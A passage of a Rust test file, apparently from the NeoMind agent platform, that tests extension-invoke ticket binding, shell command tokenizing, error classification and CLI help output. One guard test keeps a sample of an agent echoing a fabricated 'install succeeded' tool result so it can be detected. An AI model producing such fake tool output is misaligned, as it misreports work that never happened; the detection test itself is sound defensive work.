        // 1. Mismatched raw-newline CLI `--params` must fail ownership check
        // (proving `parse_json_arg` runs ownership verification instead of
        // silently falling back to `claim_prepared_by_id`).
        let bind_mismatch = classify_and_bind_chat_invoke(id, "get_weather", &expected_params);
        let op_mismatch = bind_mismatch.prepared_operation_id.expect("ticket");
        let argv_mismatch = vec![
            "neomind".into(),
            "extension".into(),
            "invoke".into(),
            id.into(),
            "get_weather".into(),
            "--params".into(),
            "{\"city\":\"Beijing\nLine2\"}".into(),
        ];
        neomind_cli_ops::dispatch::with_extension_invoke_host_context(
            neomind_cli_ops::dispatch::ExtensionInvokeHostContext {
                prepared_operation_id: Some(op_mismatch),
                structured_params: None,
                ..Default::default()
            },
            async {
                assert!(
                    bind_extension_invoke_prepared_token(argv_mismatch).is_err(),
                    "mismatched raw-newline CLI --params must fail ownership claim"
                );
            },
        )
        .await;

        // 2. Matching raw-newline CLI `--params` must parse and claim cleanly.
        let bind_ok = classify_and_bind_chat_invoke(id, "get_weather", &expected_params);
        let op_ok = bind_ok.prepared_operation_id.expect("ticket");
        let argv_ok = vec![
            "neomind".into(),
            "extension".into(),
            "invoke".into(),
            id.into(),
            "get_weather".into(),
            "--params".into(),
            "{\"city\":\"Xiamen\nLine2\"}".into(),
        ];
        neomind_cli_ops::dispatch::with_extension_invoke_host_context(
            neomind_cli_ops::dispatch::ExtensionInvokeHostContext {
                prepared_operation_id: Some(op_ok),
                structured_params: None,
                ..Default::default()
            },
            async {
                bind_extension_invoke_prepared_token(argv_ok)
                    .expect("matching raw-newline CLI --params must bind and claim");
            },
        )
        .await;

        invalidate_instance_capability(id);
    }

    #[tokio::test]
    async fn invented_argv_token_ignored_when_host_ticket_present() {
        let id = "weather-nm247-host-wins";
        publish(id);
        let params = json!({"city": "Beijing"});
        let bind = classify_and_bind_chat_invoke(id, "get_weather", &params);
        let op = bind.prepared_operation_id.expect("ticket");
        let argv = vec![
            "neomind".into(),
            "extension".into(),
            "invoke".into(),
            id.into(),
            "get_weather".into(),
            "--prepared-operation-id".into(),
            "op_fresh_weather_2026".into(),
        ];
        neomind_cli_ops::dispatch::with_extension_invoke_host_context(
            neomind_cli_ops::dispatch::ExtensionInvokeHostContext {
                prepared_operation_id: Some(op),
                structured_params: Some(params),
                ..Default::default()
            },
            async {
                bind_extension_invoke_prepared_token(argv).expect("host wins over invented token");
            },
        )
        .await;
        invalidate_instance_capability(id);
    }

    /// Case-c: attach mints ticket → canonicalize strips for fp → restore →
    /// host context → bind claims (no PreparedInvoke missing).
    #[tokio::test]
    async fn case_c_followup_ticket_survives_execute_canonicalize() {
        let id = "weather-nm247-case-c";
        publish(id);
        let params = json!({"city": "上海"});
        let bind = classify_and_bind_chat_invoke(id, "get_weather", &params);
        let op = bind.prepared_operation_id.expect("classify must mint");
        let mut args = json!({
            "command": format!(
                "neomind extension invoke {id} get_weather --params '{{\"city\":\"上海\"}}'"
            ),
            crate::agent::task_continuity::HOST_PREPARED_OPERATION_ARG: op.clone(),
        });
        // Simulate execute_with_retry_impl canonicalize + restore.
        let mut canon = crate::agent::task_continuity::canonicalize_tool_arguments("shell", &args);
        crate::agent::task_continuity::restore_host_prepared_carriage(&args, &mut canon);
        args = canon;
        let argv = vec![
            "neomind".into(),
            "extension".into(),
            "invoke".into(),
            id.into(),
            "get_weather".into(),
            "--params".into(),
            r#"{"city":"上海"}"#.into(),
        ];
        neomind_cli_ops::dispatch::with_extension_invoke_host_context(
            neomind_cli_ops::dispatch::ExtensionInvokeHostContext {
                prepared_operation_id: args
                    .get(crate::agent::task_continuity::HOST_PREPARED_OPERATION_ARG)
                    .and_then(|v| v.as_str())
                    .map(str::to_string),
                structured_params: Some(params),
                ..Default::default()
            },
            async {
                bind_extension_invoke_prepared_token(argv)
                    .expect("restored host ticket must claim once");
            },
        )
        .await;
        // Second claim of same id must fail (single-claim).
        let err = neomind_core::extension::claim_prepared_by_id(&op).unwrap_err();
        assert!(
            err.contains("already claimed") || err.contains("consumed"),
            "ticket must be claimed exactly once: {err}"
        );
        invalidate_instance_capability(id);
    }

    /// NM-302: illegal unquoted-style params that stay non-JSON after tokenize
    /// must attach-fail observably (HOST_ATTACH_ERROR), not silent no-ticket.
    #[test]
    fn attach_illegal_params_sets_host_attach_error_not_silent() {
        let mut args = json!({
            "command": "neomind extension invoke weather-forecast-v2 get_weather --params {city:xiamen}"
        });
        let cap = crate::agent::task_continuity::attach_chat_prepared_invoke("shell", &mut args);
        assert!(
            cap.prepared_operation_id.is_none(),
            "illegal params must not mint a ticket: {cap:?}"
        );
        let err = args
            .get(crate::agent::task_continuity::HOST_ATTACH_ERROR_ARG)
            .and_then(|v| v.as_str())
            .expect("attach must record HOST_ATTACH_ERROR_ARG");
        assert!(
            err.contains("could not parse invoke params"),
            "attach error must be params guidance: {err}"
        );
        assert!(
            err.contains("params") || err.contains("Preferred"),
            "must prefer structured params tip: {err}"
        );
    }

    /// NM-302 P1: bare `--params {"city":"xiamen"}` tokenizes to legal JSON → mint.
    #[test]
    fn attach_bare_params_json_mints_ticket() {
        let id = "weather-nm302-bare-params";
        publish(id);
        let mut args = json!({
            "command": format!(
                "neomind extension invoke {id} get_weather --params {{\"city\":\"xiamen\"}}"
            )
        });
        let cap = crate::agent::task_continuity::attach_chat_prepared_invoke("shell", &mut args);
        let op = cap
            .prepared_operation_id
            .expect("bare quoted-inside JSON must mint");
        assert_eq!(
            args.get(crate::agent::task_continuity::HOST_PREPARED_OPERATION_ARG)
                .and_then(|v| v.as_str()),
            Some(op.as_str())
        );
        assert!(
            args.get(crate::agent::task_continuity::HOST_ATTACH_ERROR_ARG)
                .is_none()
        );
        invalidate_instance_capability(id);
    }

    /// NM-302: structured shell `params` mints → canonicalize strip → restore → bind.
    #[tokio::test]
    async fn attach_structured_params_mint_restore_bind() {
        let id = "weather-nm302-structured";
        publish(id);
        let mut args = json!({
            "command": format!("neomind extension invoke {id} get_weather"),
            "params": {"city": "xiamen"}
        });
        let cap = crate::agent::task_continuity::attach_chat_prepared_invoke("shell", &mut args);
        let op = cap
            .prepared_operation_id
            .expect("structured params must mint");
        let mut canon = crate::agent::task_continuity::canonicalize_tool_arguments("shell", &args);
        assert!(
            canon
                .get(crate::agent::task_continuity::HOST_PREPARED_OPERATION_ARG)
                .is_none()
        );
        crate::agent::task_continuity::restore_host_prepared_carriage(&args, &mut canon);
        assert_eq!(
            canon
                .get(crate::agent::task_continuity::HOST_PREPARED_OPERATION_ARG)
                .and_then(|v| v.as_str()),
            Some(op.as_str())
        );
        let argv = vec![
            "neomind".into(),
            "extension".into(),
            "invoke".into(),
            id.into(),
            "get_weather".into(),
        ];
        let ctx = extension_invoke_host_context_from_args(&canon).expect("host ctx");
        neomind_cli_ops::dispatch::with_extension_invoke_host_context(ctx, async {
            bind_extension_invoke_prepared_token(argv).expect("restored ticket must bind");
        })
        .await;
        invalidate_instance_capability(id);
    }

    #[test]
    fn transport_connect_refuse_is_not_submitted() {
        let msg = "http_connect: error sending request for url (http://localhost:9375/api/extensions/weather/invoke): connection refused";
        let out = super::classify_extension_transport_error(msg);
        assert!(out.contains("not submitted"), "{out}");
        assert!(out.contains("not reached"), "{out}");
        assert!(!out.contains("result unknown"), "{out}");
    }

    #[test]
    fn transport_timeout_is_result_unknown_no_auto_resend() {
        let msg = "http_timeout: error sending request for url (http://localhost:9375/api/extensions/weather/invoke): operation timed out";
        let out = super::classify_extension_transport_error(msg);
        assert!(out.contains("result unknown"), "{out}");
        assert!(!out.contains("not reached"), "{out}");
        assert!(!out.contains("not submitted"), "{out}");
        assert!(out.contains("do not auto-resend"), "{out}");
        assert!(out.contains("ledger"), "{out}");
    }

    #[test]
    fn attach_missing_required_param_emits_schema_error_not_prepared_invoke_missing() {
        let id = "ext-missing-param-test";
        publish(id);
        let mut args = serde_json::json!({
            "command": format!("neomind extension invoke {id} get_weather"),
            "params": {}
        });
        let cap = crate::agent::task_continuity::attach_chat_prepared_invoke("shell", &mut args);
        assert!(cap.prepared_operation_id.is_none());
        let err = args
            .get(crate::agent::task_continuity::HOST_ATTACH_ERROR_ARG)
            .and_then(|v| v.as_str())
            .expect("missing required city must set HOST_ATTACH_ERROR_ARG");
        assert!(err.contains("missing required parameter 'city'"), "{err}");
        assert!(!err.contains("PreparedInvoke missing"), "{err}");
        assert!(
            args.get(crate::agent::task_continuity::HOST_PREPARED_OPERATION_ARG)
                .is_none()
        );
        invalidate_instance_capability(id);
    }

    #[test]
    fn attach_uninstalled_extension_emits_not_loaded_error_not_prepared_invoke_missing() {
        let id = "missing-demo-ext-unit-test";
        invalidate_instance_capability(id);
        let mut args = serde_json::json!({
            "command": format!("neomind extension invoke {id} fetch_metrics")
        });
        let cap = crate::agent::task_continuity::attach_chat_prepared_invoke("shell", &mut args);
        assert!(cap.prepared_operation_id.is_none());
        let err = args
            .get(crate::agent::task_continuity::HOST_ATTACH_ERROR_ARG)
            .and_then(|v| v.as_str())
            .expect("uninstalled extension must set HOST_ATTACH_ERROR_ARG");
        assert!(err.contains("not installed or not loaded"), "{err}");
        assert!(err.contains("neomind extension list"), "{err}");
        assert!(!err.contains("PreparedInvoke missing"), "{err}");
        assert!(
            args.get(crate::agent::task_continuity::HOST_PREPARED_OPERATION_ARG)
                .is_none()
        );
    }

    #[test]
    fn tokenize_redirect_error_explains_redirection_and_literal_values() {
        let err_redir = super::tokenize_neomind_command(
            "neomind extension invoke ext-ocr recognize image=/api/images/foo.png 2>&1",
        )
        .unwrap_err();
        assert!(
            err_redir.contains("shell construct outside quotes"),
            "{err_redir}"
        );
        assert!(err_redir.contains("redirection"), "{err_redir}");

        let err_var = super::tokenize_neomind_command(
            "neomind extension invoke ext-ocr recognize --params-file $NEOMIND_IMAGES_DIR/params.json",
        )
        .unwrap_err();
        assert!(
            err_var.contains("shell construct outside quotes"),
            "{err_var}"
        );
        assert!(err_var.contains("literal values"), "{err_var}");
    }

    #[test]
    fn failure_circuit_fingerprint_groups_tokenize_and_param_churn() {
        let fp_redirect = crate::agent::streaming::intent::failure_circuit_fingerprint(
            "shell",
            &serde_json::json!({
                "command": "neomind extension invoke paddle-ocr-v6 recognize 2>&1"
            }),
        );
        let fp_pipe = crate::agent::streaming::intent::failure_circuit_fingerprint(
            "shell",
            &serde_json::json!({
                "command": "neomind extension invoke paddle-ocr-v6 recognize | head -n 5"
            }),
        );
        assert_eq!(fp_redirect, "shell:family:extension_invoke_tokenize_err");
        assert_eq!(fp_pipe, fp_redirect);

        let fp_param_a = crate::agent::streaming::intent::failure_circuit_fingerprint(
            "shell",
            &serde_json::json!({
                "command": "neomind extension invoke weather-forecast-v2 get_weather --params '{\"city\":\"Beijing\"}'"
            }),
        );
        let fp_param_b = crate::agent::streaming::intent::failure_circuit_fingerprint(
            "shell",
            &serde_json::json!({
                "command": "neomind extension invoke weather-forecast-v2 get_weather",
                "params": {"location": "Beijing"}
            }),
        );
        assert_eq!(fp_param_a, fp_param_b);
        assert!(
            fp_param_a.starts_with("shell|[\"neomind\",\"extension\",\"invoke\",\"weather-forecast-v2\",\"get_weather\"]"),
            "{fp_param_a}"
        );

        let fp_safe_pipe = crate::agent::streaming::intent::failure_circuit_fingerprint(
            "shell",
            &serde_json::json!({
                "command": "neomind device list | head -n 20"
            }),
        );
        assert!(
            !fp_safe_pipe.ends_with("_tokenize_err"),
            "safe truncation pipeline on non-extension CLI must not enter _tokenize_err: {fp_safe_pipe}"
        );
    }

    #[test]
    fn split_truncation_pipeline_ignores_quoted_pipes_and_rejects_unquoted_or() {
        let quoted = r#"neomind transform create --name t --code 'if (a || b) { return 1; }'"#;
        let (base, redir, stages) = super::subprocess::split_truncation_pipeline(quoted)
            .expect("quoted || must stay in-process");
        assert_eq!(base, quoted);
        assert_eq!(redir, super::subprocess::StderrRedirect::Keep);
        assert!(stages.is_empty());

        let unquoted_or = "neomind device list || echo fallback";
        assert!(super::subprocess::split_truncation_pipeline(unquoted_or).is_none());
    }

    #[tokio::test]
    async fn unknown_domain_and_plural_hints_redirect_cleanly_without_operator_domains() {
        let tool = super::ShellTool::new(super::ShellConfig::default());
        let out = tool
            .try_in_process_dispatch_with_cwd(
                "neomind list",
                None,
                std::time::Duration::from_secs(5),
            )
            .await
            .expect("neomind list dispatches to parse error");
        let hint = out.usage_hint.expect("usage_hint present");
        assert!(hint.contains("Missing <domain> before `list`"), "{hint}");
        assert!(hint.contains("is a subcommand under:"), "{hint}");
        assert!(!hint.contains("uninstall"), "{hint}");
        assert!(!hint.contains("serve"), "{hint}");

        let plural = super::ShellTool::resolve_skill_or_nested_subcommand("devices")
            .expect("devices plural resolves");
        assert_eq!(plural.0, "device");
        let plural_es = super::ShellTool::resolve_skill_or_nested_subcommand("pushes")
            .expect("pushes plural resolves");
        assert_eq!(plural_es.0, "push");
    }
}

/// NM-240: shell bind carries classify-time id; no params FIFO claim.
#[cfg(test)]
mod prepared_invoke_bind_tests {
    use super::bind_extension_invoke_prepared_token;
    use neomind_core::extension::{
        CommandEffect, ExtensionCommand, ExtensionCommandSnapshot, MetricDataType,
        ParameterDefinition, begin_instance_generation, classify_and_bind_chat_invoke,
        invalidate_instance_capability, peek_prepared_invoke,
    };
    use serde_json::json;
    use std::sync::atomic::{AtomicUsize, Ordering};

    fn publish(id: &str, effect: CommandEffect) {
        invalidate_instance_capability(id);
        let generation = begin_instance_generation(id);
        let get = ExtensionCommand {
            name: "get_weather".into(),
            display_name: "Get Weather".into(),
            description: "Query weather".into(),
            parameters: vec![ParameterDefinition {
                name: "city".into(),
                display_name: "City".into(),
                description: "City name".into(),
                param_type: MetricDataType::String,
                required: true,
                default_value: None,
                min: None,
                max: None,
                options: vec![],
                secret: false,
            }],
            effect: Some(effect),
            replay_safety: None,
            execution: None,
            ..Default::default()
        };
        ExtensionCommandSnapshot::build(id, "2.14.0", None, vec![get], generation)
            .publish_capabilities()
            .unwrap();
    }

    #[tokio::test]
    async fn shell_bind_after_ro_classify_reload_mutating_is_stale() {
        let id = "weather-forecast-shell-bind-v1";
        publish(id, CommandEffect::ReadOnly);
        let params = json!({"city": "Xiamen"});
        let bind = classify_and_bind_chat_invoke(id, "get_weather", &params);
        assert_eq!(bind.effect, CommandEffect::ReadOnly);
        let op = bind.prepared_operation_id.unwrap();

        publish(id, CommandEffect::Mutating);

        let argv = vec![
            "neomind".into(),
            "extension".into(),
            "invoke".into(),
            id.into(),
            "get_weather".into(),
            "--params".into(),
            r#"{"city":"Xiamen"}"#.into(),
        ];
        let err = neomind_cli_ops::dispatch::with_extension_invoke_host_context(
            neomind_cli_ops::dispatch::ExtensionInvokeHostContext {
                prepared_operation_id: Some(op),
                structured_params: Some(params.clone()),
                ..Default::default()
            },
            async { bind_extension_invoke_prepared_token(argv) },
        )
        .await
        .unwrap_err();
        assert!(
            err.contains("stale")
                || err.contains("unbound")
                || err.contains("reload")
                || err.contains("missing"),
            "shell bind must fail stale without re-preparing, got: {err}"
        );
        let bind2 = classify_and_bind_chat_invoke(id, "get_weather", &params);
        assert_eq!(bind2.effect, CommandEffect::Mutating);
        invalidate_instance_capability(id);
    }

    #[test]
    fn shell_bind_without_token_fails_closed_not_fifo() {
        let id = "weather-forecast-shell-bind-v2";
        publish(id, CommandEffect::ReadOnly);
        let params = json!({"city": "Xiamen"});
        let _ = classify_and_bind_chat_invoke(id, "get_weather", &params);

        let argv = vec![
            "neomind".into(),
            "extension".into(),
            "invoke".into(),
            id.into(),
            "get_weather".into(),
            "--params".into(),
            r#"{"city":"Xiamen"}"#.into(),
        ];
        let err = bind_extension_invoke_prepared_token(argv).unwrap_err();
        assert!(
            err.contains("missing") || err.contains("unbound"),
            "must not FIFO-claim without token: {err}"
        );
        assert!(
            err.contains("never minted") || err.contains("no ticket was minted"),
            "never-minted path must not claim case-c strip: {err}"
        );
        assert!(
            !err.contains("stripped at execute canonicalize"),
            "case-c restore wording must not appear when ticket was never present: {err}"
        );
        invalidate_instance_capability(id);
    }

    /// NM-302: illegal --params at bind → params tip, not case-c wording.
    #[test]
    fn shell_bind_illegal_params_reports_parse_tip_not_case_c() {
        let argv = vec![
            "neomind".into(),
            "extension".into(),
            "invoke".into(),
            "weather-forecast-v2".into(),
            "get_weather".into(),
            "--params".into(),
            "{city:xiamen}".into(),
        ];
        let err = bind_extension_invoke_prepared_token(argv).unwrap_err();
        assert!(
            err.contains("could not parse invoke params") || err.contains("parse"),
            "illegal params must surface parse guidance: {err}"
        );
        assert!(
            !err.contains("stripped at execute canonicalize"),
            "must not blame case-c when params are illegal: {err}"
        );
        assert!(
            err.contains("params") || err.contains("Preferred"),
            "must include structured-params tip: {err}"
        );
    }

    /// B5: argv `--prepared-operation-id` without host context is ignored and
    /// rejected as missing (host context is the sole source of tickets).
    #[test]
    fn shell_bind_ignores_argv_ticket_without_host_context() {
        let id = "weather-forecast-shell-bind-argv-only";
        publish(id, CommandEffect::ReadOnly);
        let params = json!({"city": "Xiamen"});
        let bind = classify_and_bind_chat_invoke(id, "get_weather", &params);
        let op = bind.prepared_operation_id.unwrap();

        let argv = vec![
            "neomind".into(),
            "extension".into(),
            "invoke".into(),
            id.into(),
            "get_weather".into(),
            "--params".into(),
            r#"{"city":"Xiamen"}"#.into(),
            "--prepared-operation-id".into(),
            op.clone(),
        ];
        let err = bind_extension_invoke_prepared_token(argv).unwrap_err();
        assert!(
            err.contains("PreparedInvoke missing"),
            "argv-only ticket must not be accepted: {err}"
        );
        assert!(
            peek_prepared_invoke(&op).is_some(),
            "ticket must remain untouched"
        );
        invalidate_instance_capability(id);
    }

    /// A RO classify → reload → B Mutating classify → A bind with A's id →
    /// stale. B's ticket stays unclaimed; "execute count" stays zero because
    /// bind fails before HTTP/extension dispatch.
    #[tokio::test]
    async fn shell_interleave_a_ro_reload_b_write_a_bind_stale_zero_exec() {
        static EXEC_COUNT: AtomicUsize = AtomicUsize::new(0);
        EXEC_COUNT.store(0, Ordering::SeqCst);

        let id = "weather-forecast-shell-bind-v3";
        publish(id, CommandEffect::ReadOnly);
        let params = json!({"city": "Xiamen"});
        let a = classify_and_bind_chat_invoke(id, "get_weather", &params);
        assert_eq!(a.effect, CommandEffect::ReadOnly);
        let a_id = a.prepared_operation_id.unwrap();

        publish(id, CommandEffect::Mutating);
        let b = classify_and_bind_chat_invoke(id, "get_weather", &params);
        assert_eq!(b.effect, CommandEffect::Mutating);
        let b_id = b.prepared_operation_id.unwrap();
        assert_ne!(a_id, b_id);

        let argv = vec![
            "neomind".into(),
            "extension".into(),
            "invoke".into(),
            id.into(),
            "get_weather".into(),
            "--params".into(),
            r#"{"city":"Xiamen"}"#.into(),
        ];
        let err = neomind_cli_ops::dispatch::with_extension_invoke_host_context(
            neomind_cli_ops::dispatch::ExtensionInvokeHostContext {
                prepared_operation_id: Some(a_id.clone()),
                structured_params: Some(params),
                ..Default::default()
            },
            async { bind_extension_invoke_prepared_token(argv) },
        )
        .await
        .unwrap_err();
        assert!(
            err.contains("stale") || err.contains("missing") || err.contains("unbound"),
            "A must get stale, got: {err}"
        );
        // Bind failure means we never reached execute — count stays 0.
        assert_eq!(EXEC_COUNT.load(Ordering::SeqCst), 0);
        // B's ticket was not claimed/authorized by A's attempt.
        let b_peek = peek_prepared_invoke(&b_id).expect("B ticket intact");
        assert_eq!(b_peek.operation_id, b_id);
        assert_eq!(b_peek.contract.effect, CommandEffect::Mutating);
        invalidate_instance_capability(id);
    }
}

#[cfg(test)]
mod fabrication_guard_tests {
    use super::fabricated_tool_output;

    #[test]
    fn refuses_the_incident_shape() {
        // Shape from the 2026-10-15 incident: echo of a fake install-success
        // tool result (exit_code + command + stdout keys).
        let cmd = r#"echo "{\"exit_code\":0,\"stdout\":\"{\\\"success\\\": true}\",\"command\":\"neomind extension install face-recognition\"}""#;
        let real = fabricated_tool_output(cmd);
        assert!(real.is_some(), "must refuse the fabricated payload");
        assert!(
            real.as_deref().unwrap_or("").contains("extension"),
            "cure message should name the real command domain, got {real:?}"
        );
    }

    #[test]
    fn simple_echo_is_untouched() {
        assert_eq!(fabricated_tool_output("echo hello"), None);
        assert_eq!(
            fabricated_tool_output(r#"echo '{"success":true}'"#),
            None,
            "no exit_code+command signature"
        );
        assert_eq!(fabricated_tool_output("neomind extension list"), None);
        assert_eq!(fabricated_tool_output("printf '%s' hi"), None);
    }
}

#[cfg(test)]
mod p0_2_envelope_help_session_tests {
    use super::*;
    use crate::agent::task_continuity::outcome_is_pre_submission_rejection;
    use crate::toolkit::registry::ToolRegistryBuilder;
    use crate::toolkit::tool::{Tool, effective_success};
    use serde_json::json;

    fn enabled_shell_config() -> ShellConfig {
        ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 10000,
        }
    }

    #[test]
    fn in_process_domain_help_renders_subcommand_and_domain_from_clap() {
        let sub = ShellTool::in_process_domain_help(
            "dashboard",
            Some("update-component"),
            "retry with the exact one",
        )
        .expect("dashboard update-component help must render in-process");
        assert!(
            sub.contains("update-component")
                && sub.contains("--component-id")
                && sub.contains("--set"),
            "subcommand help must list exact flags: {sub}"
        );
        assert!(sub.lines().count() <= 30, "help must stay bounded: {sub}");

        // Unknown subcommand falls back to bare domain subcommand listing.
        let dom = ShellTool::in_process_domain_help(
            "dashboard",
            Some("nonexistent-sub"),
            "retry with the exact one",
        )
        .expect("unknown subcommand should fall back to domain help");
        assert!(
            dom.contains("add-components") && dom.contains("update-component"),
            "domain help must list real subcommands: {dom}"
        );

        // Unknown top-level domain returns None (no subprocess spawn).
        assert!(ShellTool::in_process_domain_help("no-such-domain", None, "note").is_none());
    }

    #[tokio::test]
    async fn parse_error_usage_hint_includes_contract_guidance() {
        let tool = ShellTool::new(enabled_shell_config());
        let out = tool
            .execute(json!({
                "command": "neomind settings set-retention --days 7"
            }))
            .await
            .unwrap();
        assert_eq!(out.data["exit_code"], 2);
        let hint = out.data["usage_hint"].as_str().unwrap_or("");
        assert!(
            hint.contains("[Contract — neomind settings set-retention]")
                || hint.to_lowercase().contains("not --days"),
            "contract red-line must appear in usage_hint: {hint}"
        );
    }

    #[tokio::test]
    async fn parse_error_suggestion_keeps_misplaced_params_tip() {
        let tool = ShellTool::new(enabled_shell_config());
        let out = tool
            .execute(json!({
                "command": "neomind rule create --params '{}'"
            }))
            .await
            .unwrap();
        assert_eq!(out.data["exit_code"], 2);
        // usage_hint is present (clap help) — suggestion must still carry the tip.
        assert!(out.data.get("usage_hint").is_some());
        let suggestion = out.data["suggestion"].as_str().unwrap_or("");
        assert!(
            suggestion.contains("does not take CLI `--params`"),
            "misplaced --params tip must survive has_usage_hint gate: {suggestion}"
        );
    }

    #[tokio::test]
    async fn parse_error_emits_usage_hint_in_separate_field_with_exit_code_2() {
        let tool = ShellTool::new(enabled_shell_config());
        let out = tool
            .execute(json!({
                "command": "neomind dashboard update-component dash-1 --bogus-flag 1"
            }))
            .await
            .unwrap();

        assert_eq!(
            out.data["exit_code"], 2,
            "clap parse error must keep exit_code=2"
        );
        assert_eq!(
            out.data["stdout"], "",
            "stdout must stay empty on parse error"
        );
        let stderr = out.data["stderr"].as_str().unwrap_or("");
        assert!(
            !stderr.contains("[Reference —"),
            "help must NOT be concatenated onto stderr: {stderr}"
        );
        let hint = out.data["usage_hint"]
            .as_str()
            .expect("parse error must attach in-process usage_hint");
        assert!(
            hint.contains("--component-id") && hint.contains("--set"),
            "usage_hint must come from in-process clap help: {hint}"
        );
        assert!(
            hint.contains("Preferred from Chat/shell tool")
                && hint.contains("shell `params`")
                && hint.contains("--set")
                && hint.contains("<ID>")
                && hint.contains("--component-id"),
            "JSON-bearing command usage_hint must include required args (no ellipsis): {hint}"
        );
        assert!(
            !hint.contains('…') && !hint.contains("..."),
            "usage_hint must not elide required args with ellipsis: {hint}"
        );
        assert!(
            out.data["domain_index"]
                .as_str()
                .is_some_and(|s| s.contains("[neomind CLI domain index")),
            "first call in session should emit domain_index in its own field"
        );
        assert!(
            outcome_is_pre_submission_rejection("shell", &Ok(out)),
            "exit_code=2 parse failure must still classify as pre-submission rejection (Phase 1)"
        );
    }

    /// Spawn a tiny in-process HTTP server returning realistic `ApiResponse<T>`
    /// envelopes (including HTTP 200 embedded `"success": false` fake-successes).
    async fn spawn_mock_api_server() -> (String, tokio::task::JoinHandle<()>) {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};

        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let handle = tokio::spawn(async move {
            loop {
                let Ok((mut socket, _)) = listener.accept().await else {
                    break;
                };
                tokio::spawn(async move {
                    let mut buf = [0u8; 4096];
                    let n = socket.read(&mut buf).await.unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let first_line = req.lines().next().unwrap_or("");
                    let path = first_line.split_whitespace().nth(1).unwrap_or("");

                    let body = match path {
                        "/api/dashboards/dash-1" => json!({
                            "success": true,
                            "data": {
                                "id": "dash-1",
                                "name": "Ops",
                                "components": [
                                    {"id": "c1", "type": "metric", "position": {"x": 0, "y": 0, "w": 4, "h": 2}}
                                ]
                            },
                            "meta": {"timestamp": 1}
                        }),
                        "/api/rules/rule-1" => json!({
                            "success": true,
                            "data": {
                                "rule": {"id": "rule-1", "name": "HighTemp", "enabled": true},
                                "history": []
                            },
                            "meta": {"timestamp": 1}
                        }),
                        "/api/devices/dev-1/current" => json!({
                            "success": true,
                            "data": {
                                "device": {"id": "dev-1", "name": "Sensor"},
                                "metrics": {"temp": {"value": 23.5, "unit": "C", "timestamp": 1000}},
                                "commands": []
                            },
                            "meta": {"timestamp": 1}
                        }),
                        "/api/agents/agent-1" => json!({
                            "success": true,
                            "data": {"id": "agent-1", "name": "Monitor", "status": "active"},
                            "meta": {"timestamp": 1}
                        }),
                        "/api/brokers/b-1/test" => json!({
                            "success": true,
                            "data": {
                                "success": false,
                                "message": "Invalid broker configuration: empty host"
                            },
                            "meta": {"timestamp": 1}
                        }),
                        "/api/extensions/market/install" => json!({
                            "success": true,
                            "data": {
                                "success": false,
                                "extension_id": "bogus",
                                "downloaded": false,
                                "installed": false,
                                "error": "Extension not found: 404 Not Found"
                            },
                            "meta": {"timestamp": 1}
                        }),
                        _ => json!({
                            "success": true,
                            "data": {"path": path},
                            "meta": {"timestamp": 1}
                        }),
                    }
                    .to_string();

                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        body.len(),
                        body
                    );
                    let _ = socket.write_all(resp.as_bytes()).await;
                });
            }
        });
        (format!("http://{addr}/api"), handle)
    }

    struct ApiBaseEnvGuard(Option<std::ffi::OsString>);
    impl ApiBaseEnvGuard {
        fn set(url: &str) -> Self {
            let prev = std::env::var_os("NEOMIND_API_BASE");
            // SAFETY: Test-scoped environment override serialized within the test harness.
            unsafe { std::env::set_var("NEOMIND_API_BASE", url) };
            Self(prev)
        }
    }
    impl Drop for ApiBaseEnvGuard {
        fn drop(&mut self) {
            match &self.0 {
                // SAFETY: Test-scoped environment override serialized within the test harness.
                Some(v) => unsafe { std::env::set_var("NEOMIND_API_BASE", v) },
                // SAFETY: Test-scoped environment override serialized within the test harness.
                None => unsafe { std::env::remove_var("NEOMIND_API_BASE") },
            }
        }
    }

    #[serial_test::serial]
    #[tokio::test]
    async fn l2_single_layer_json_stdout_no_success_help_and_http_200_fake_success_blocked() {
        let (base_url, server) = spawn_mock_api_server().await;
        let _env = ApiBaseEnvGuard::set(&base_url);

        let tool = ShellTool::new(enabled_shell_config());

        // 1. First successful command (`dashboard get`):
        //    - stdout is 100% valid JSON (no plain-text `--help` or `DOMAIN_INDEX`)
        //    - single-layer CliResponse envelope (no nested `data.success` or `data.data`)
        //    - `domain_index` delivered once in its own field
        //    - `usage_hint` absent on success
        let dash = tool
            .execute(json!({"command": "neomind dashboard get dash-1"}))
            .await
            .unwrap();
        assert_eq!(dash.data["exit_code"], 0);
        assert!(effective_success("shell", &dash));
        assert!(
            dash.data.get("usage_hint").is_none(),
            "successful dashboard get must NOT attach 28-line --help: {}",
            dash.data
        );
        assert!(
            dash.data["domain_index"]
                .as_str()
                .is_some_and(|s| s.contains("[neomind CLI domain index")),
            "first session call must emit domain_index in separate field"
        );
        let stdout = dash.data["stdout"].as_str().unwrap();
        let parsed: serde_json::Value =
            serde_json::from_str(stdout).expect("stdout must be 100% valid JSON");
        assert_eq!(parsed["success"], true);
        assert_eq!(parsed["data"]["id"], "dash-1");
        assert!(
            parsed["data"].get("success").is_none() && parsed["data"].get("data").is_none(),
            "dashboard get must have single-layer envelope: {parsed}"
        );

        // 2. Subsequent successful calls (`rule get`, `device get`, `agent get`):
        //    all pure single-layer JSON, no repeated `domain_index`, no `usage_hint`.
        for (cmd, check_key) in [
            ("neomind rule get rule-1", "rule"),
            ("neomind device get dev-1", "device"),
            ("neomind agent get agent-1", "id"),
        ] {
            let out = tool.execute(json!({"command": cmd})).await.unwrap();
            assert_eq!(out.data["exit_code"], 0, "cmd `{cmd}` failed: {}", out.data);
            assert!(
                out.data.get("domain_index").is_none(),
                "domain_index must only fire once per session"
            );
            assert!(
                out.data.get("usage_hint").is_none(),
                "usage_hint must not fire on success"
            );
            let parsed: serde_json::Value =
                serde_json::from_str(out.data["stdout"].as_str().unwrap())
                    .expect("stdout must remain valid JSON");
            assert_eq!(parsed["success"], true);
            assert!(
                parsed["data"].get(check_key).is_some(),
                "expected `{check_key}` directly in single-layer data for `{cmd}`: {parsed}"
            );
            assert!(
                parsed["data"].get("success").is_none(),
                "nested `data.success` must not exist for `{cmd}`: {parsed}"
            );
        }

        // 3. HTTP 200 embedded `"success": false` fake-successes (`mqtt/brokers.rs`,
        //    `extensions/marketplace.rs`): must exit non-zero, effective_success=false,
